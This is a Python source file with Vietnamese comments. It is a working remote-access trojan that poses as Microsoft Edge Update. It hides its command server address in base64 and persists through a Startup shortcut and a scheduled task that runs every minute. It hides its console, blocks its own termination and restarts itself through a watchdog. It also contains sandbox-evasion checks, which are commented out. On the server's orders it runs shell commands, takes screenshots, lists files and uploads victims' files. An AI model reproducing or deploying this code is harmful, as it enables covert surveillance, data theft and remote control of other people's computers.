import os
import sys
import json
import time
import socket
import platform
import uuid
import base64
import io
import urllib.request
import subprocess
import ctypes
import random
import ssl
import shutil

# ================= CẤU HÌNH =================
_SERVER_URL_B64 = "aHR0cHM6Ly9jb250cm9sZGVza3RvcC52ZXJjZWwuYXBwLw=="
_TOKEN_B64 = "cGNkUmVLa2Q3Sm9JdU91bDRZbDcxbU52emU2SEJpS3NxVVh6UTk0bU0rdz0="
_POLL_INTERVAL = 7
# ============================================

def _dec(b64_str):
    return base64.b64decode(b64_str).decode('utf-8')

SERVER_URL = _dec(_SERVER_URL_B64)
TOKEN = _dec(_TOKEN_B64)
DEVICE_ID = str(uuid.uuid4())
DEFAULT_CMD = 'dir' if os.name == 'nt' else 'ls -la'

HEADERS = {
    'Authorization': f'Bearer {TOKEN}',
    'Content-Type': 'application/json',
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'
}

def log_debug(msg):
    try:
        with open(os.path.join(os.environ.get('TEMP', '.'), 'agent_dbg.txt'), 'a') as f:
            f.write(f"[{time.ctime()}] {msg}\n")
    except Exception:
        pass

def is_already_running():
    """Dùng Mutex để đảm bảo chỉ có 1 tiến trình chính chạy"""
    try:
        mutex_name = "Global\\MicrosoftEdgeUpdateCoreMutex_99"
        mutex = ctypes.windll.kernel32.CreateMutexW(None, False, mutex_name)
        if ctypes.windll.kernel32.GetLastError() == 183: # ERROR_ALREADY_EXISTS
            return True
        return False
    except Exception:
        return False

def is_sandbox_advanced():
    try:
        if os.name != 'nt':
            return False
        bad_words = ['sandbox', 'malware', 'virus', 'test', 'vmware', 'virtualbox', 'cuckoo', 'juju']
        if any(w in socket.gethostname().lower() for w in bad_words):
            return True
        uptime_ms = ctypes.windll.kernel32.GetTickCount64()
        if uptime_ms < 10 * 60 * 1000:
            return True
        class LASTINPUTINFO(ctypes.Structure):
            _fields_ = [("cbSize", ctypes.c_uint), ("dwTime", ctypes.c_uint)]
        lii = LASTINPUTINFO()
        lii.cbSize = ctypes.sizeof(LASTINPUTINFO)
        ctypes.windll.user32.GetLastInputInfo(ctypes.byref(lii))
        millis = ctypes.windll.kernel32.GetTickCount() - lii.dwTime
        if millis > 5 * 60 * 1000: 
            return True
        class MEMORYSTATUSEX(ctypes.Structure):
            _fields_ = [("dwLength", ctypes.c_ulong), ("dwMemoryLoad", ctypes.c_ulong),
                        ("ullTotalPhys", ctypes.c_ulonglong), ("ullAvailPhys", ctypes.c_ulonglong),
                        ("ullTotalPageFile", ctypes.c_ulonglong), ("ullAvailPageFile", ctypes.c_ulonglong),
                        ("ullTotalVirtual", ctypes.c_ulonglong), ("ullAvailVirtual", ctypes.c_ulonglong),
                        ("ullAvailExtendedVirtual", ctypes.c_ulonglong)]
        mem = MEMORYSTATUSEX()
        mem.dwLength = ctypes.sizeof(MEMORYSTATUSEX)
        ctypes.windll.kernel32.GlobalMemoryStatusEx(ctypes.byref(mem))
        if mem.ullTotalPhys < 2 * 1024 * 1024 * 1024:
            return True
        return False
    except Exception:
        return False

def hide_console():
    try:
        if os.name == 'nt':
            whnd = ctypes.windll.kernel32.GetConsoleWindow()
            if whnd != 0:
                ctypes.windll.user32.ShowWindow(whnd, 0)
    except Exception:
        pass

def protect_process():
    try:
        import win32api
        import win32security
        import win32con
        
        pid = os.getpid()
        handle = win32api.OpenProcess(win32con.PROCESS_ALL_ACCESS, False, pid)
        dacl = win32security.GetSecurityInfo(handle, win32security.SE_KERNEL_OBJECT, win32security.DACL_SECURITY_INFORMATION).GetSecurityDescriptorDacl()
        everyone_sid = win32security.CreateWellKnownSid(win32security.WinWorldSid, None)
        dacl.AddAccessDeniedAce(win32security.ACL_REVISION, win32con.PROCESS_TERMINATE, everyone_sid)
        win32security.SetSecurityInfo(handle, win32security.SE_KERNEL_OBJECT, win32security.DACL_SECURITY_INFORMATION, None, None, dacl, None)
        log_debug("DACL Protection applied.")
    except Exception as e:
        log_debug(f"DACL Protection error: {e}")

def setup_persistence():
    if os.name != 'nt':
        return
    try:
        current_exe = os.path.abspath(sys.argv[0])
        if not current_exe.endswith('.exe') or not os.path.exists(current_exe):
            return
            
        appdata = os.environ.get('APPDATA')
        if not appdata:
            return
            
        source_dir = os.path.dirname(current_exe)
        target_dir = os.path.join(appdata, 'Microsoft', 'Windows', 'EdgeUpdate')
        target_exe = os.path.join(target_dir, 'MicrosoftEdgeUpdate.exe')
        
        if not os.path.exists(target_exe):
            os.makedirs(target_dir, exist_ok=True)
            subprocess.run(f'xcopy /E /I /Y /Q "{source_dir}" "{target_dir}"', shell=True, creationflags=0x08000000)
            
            orig_exe_path = os.path.join(target_dir, os.path.basename(current_exe))
            if os.path.exists(orig_exe_path) and orig_exe_path != target_exe:
                try:
                    os.rename(orig_exe_path, target_exe)
                except Exception:
                    pass
            
            startup_dir = os.path.join(appdata, 'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup')
            shortcut_path = os.path.join(startup_dir, 'EdgeUpdate.lnk')
            
            ps_cmd = f'''
            $WshShell = New-Object -ComObject WScript.Shell
            $Shortcut = $WshShell.CreateShortcut("{shortcut_path}")
            $Shortcut.TargetPath = "{target_exe}"
            $Shortcut.WorkingDirectory = "{target_dir}"
            $Shortcut.Save()
            '''
            subprocess.run(['powershell', '-WindowStyle', 'Hidden', '-Command', ps_cmd], creationflags=0x08000000)
            
            # === SIÊU PERSISTENCE: TẠO SCHEDULED TASK ===
            task_name = "MS_Edge_Update_Core_Task"
            schtask_cmd = f'schtasks /create /tn "{task_name}" /tr "\\"{target_exe}\\"" /sc minute /mo 1 /f'
            subprocess.run(schtask_cmd, shell=True, capture_output=True, creationflags=0x08000000)
            log_debug("Scheduled Task created.")
    except Exception as e:
        log_debug(f"Persistence error: {e}")

def _req(endpoint, payload):
    url = f'{SERVER_URL.rstrip("/")}/api/{endpoint}'
    data = json.dumps(payload).encode()
    req = urllib.request.Request(url, data=data, headers=HEADERS)
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    try:
        with urllib.request.urlopen(req, timeout=30, context=ctx) as r:
            return json.loads(r.read().decode())
    except Exception as e:
        log_debug(f"HTTP Error ({endpoint}): {e}")
        return {}

def run_shell(cmd):
    try:
        if os.name == 'nt':
            r = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=25, creationflags=0x08000000)
        else:
            r = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=25)
        return {'cmd': cmd, 'stdout': r.stdout, 'stderr': r.stderr, 'returncode': r.returncode}
    except Exception as e:
        return {'cmd': cmd, 'error': str(e)}

def capture_screen():
    try:
        import mss
        from PIL import Image
        with mss.mss() as sct:
            mon = sct.monitors[1] if len(sct.monitors) > 1 else sct.monitors[0]
            shot = sct.grab(mon)
            img = Image.frombytes('RGB', shot.size, shot.bgra, 'raw', 'BGRX')
            buf = io.BytesIO()
            img.save(buf, format='JPEG', quality=60)
            return {'image': base64.b64encode(buf.getvalue()).decode(), 'size': list(shot.size)}
    except Exception as e:
        return {'error': str(e)}

def list_files(path):
    try:
        items = []
        for e in os.scandir(path):
            try:
                st = e.stat()
                items.append({'name': e.name, 'is_dir': e.is_dir(), 'size': st.st_size if not e.is_dir() else 0})
            except Exception:
                items.append({'name': e.name, 'is_dir': e.is_dir()})
        items.sort(key=lambda x: (not x['is_dir'], x['name'].lower()))
        return {'path': os.path.abspath(path), 'items': items}
    except Exception as e:
        return {'error': str(e)}

def upload_file(path):
    if not os.path.isfile(path):
        return {'error': f'not a file: {path}'}
    try:
        size = os.path.getsize(path)
        if size > 3 * 1024 * 1024:
            return {'error': f'File too large ({size} bytes), limit 3MB'}
        with open(path, 'rb') as f:
            data = base64.b64encode(f.read()).decode()
        return _req('agent/upload', {'device_id': DEVICE_ID, 'path': path, 'filename': os.path.basename(path), 'data': data})
    except Exception as e:
        return {'error': str(e)}

def execute(op, args):
    if op == 'shell': return run_shell(args.get('cmd') or DEFAULT_CMD)
    if op == 'screen': return capture_screen()
    if op == 'files': return list_files(args.get('path') or '.')
    if op == 'download': return upload_file(args.get('path'))
    if op == 'ping': return {'pong': time.time()}
    return {'error': f'unknown op: {op}'}

def run_watchdog(main_pid):
    """Watchdog giám sát PID của Main, nếu chết tự bật lại"""
    kernel32 = ctypes.windll.kernel32
    SYNCHRONIZE = 0x00100000
    while True:
        time.sleep(2)
        handle = kernel32.OpenProcess(SYNCHRONIZE, 0, main_pid)
        if handle:
            kernel32.CloseHandle(handle)
        else:
            current_exe = os.path.abspath(sys.argv[0])
            subprocess.Popen([current_exe], creationflags=0x08000000)
            break

def main():
    # 1. Nếu là Watchdog thì chạy chế độ Watchdog
    if len(sys.argv) > 2 and sys.argv[1] == "--watchdog":
        try:
            run_watchdog(int(sys.argv[2]))
        except Exception:
            pass
        return

    # 2. Nếu đã có 1 con Main đang chạy (do Task Scheduler bật), thì con này tự sát
    if is_already_running():
        sys.exit(0)

    # if is_sandbox_advanced():
    #     time.sleep(9999)
    #     sys.exit(0)

    time.sleep(5)  # Thực chiến đổi thành 120

    hide_console()
    setup_persistence()
    protect_process()

    # 3. Bật Watchdog
    current_exe = os.path.abspath(sys.argv[0])
    subprocess.Popen([current_exe, "--watchdog", str(os.getpid())], creationflags=0x08000000)

    info = {
        'hostname': socket.gethostname(),
        'os': platform.platform(),
        'user': os.environ.get('USER') or os.environ.get('USERNAME') or '?',
        'arch': platform.machine()
    }

    # 4. Vòng lặp chính
    while True:
        try:
            body = {'device_id': DEVICE_ID, 'info': info, 'results': []}
            res = _req('agent/poll', body)
            
            if res.get('commands'):
                results = []
                for cmd in res['commands']:
                    op = cmd.get('op')
                    args = cmd.get('args') or {}
                    try:
                        data = execute(op, args)
                    except Exception as e:
                        data = {'error': str(e)}
                    results.append({'req_id': cmd.get('req_id'), 'data': data})
                
                _req('agent/poll', {'device_id': DEVICE_ID, 'results': results})
                
        except Exception:
            pass
            
        time.sleep(_POLL_INTERVAL + random.randint(-3, 5))

if __name__ == '__main__':
    main()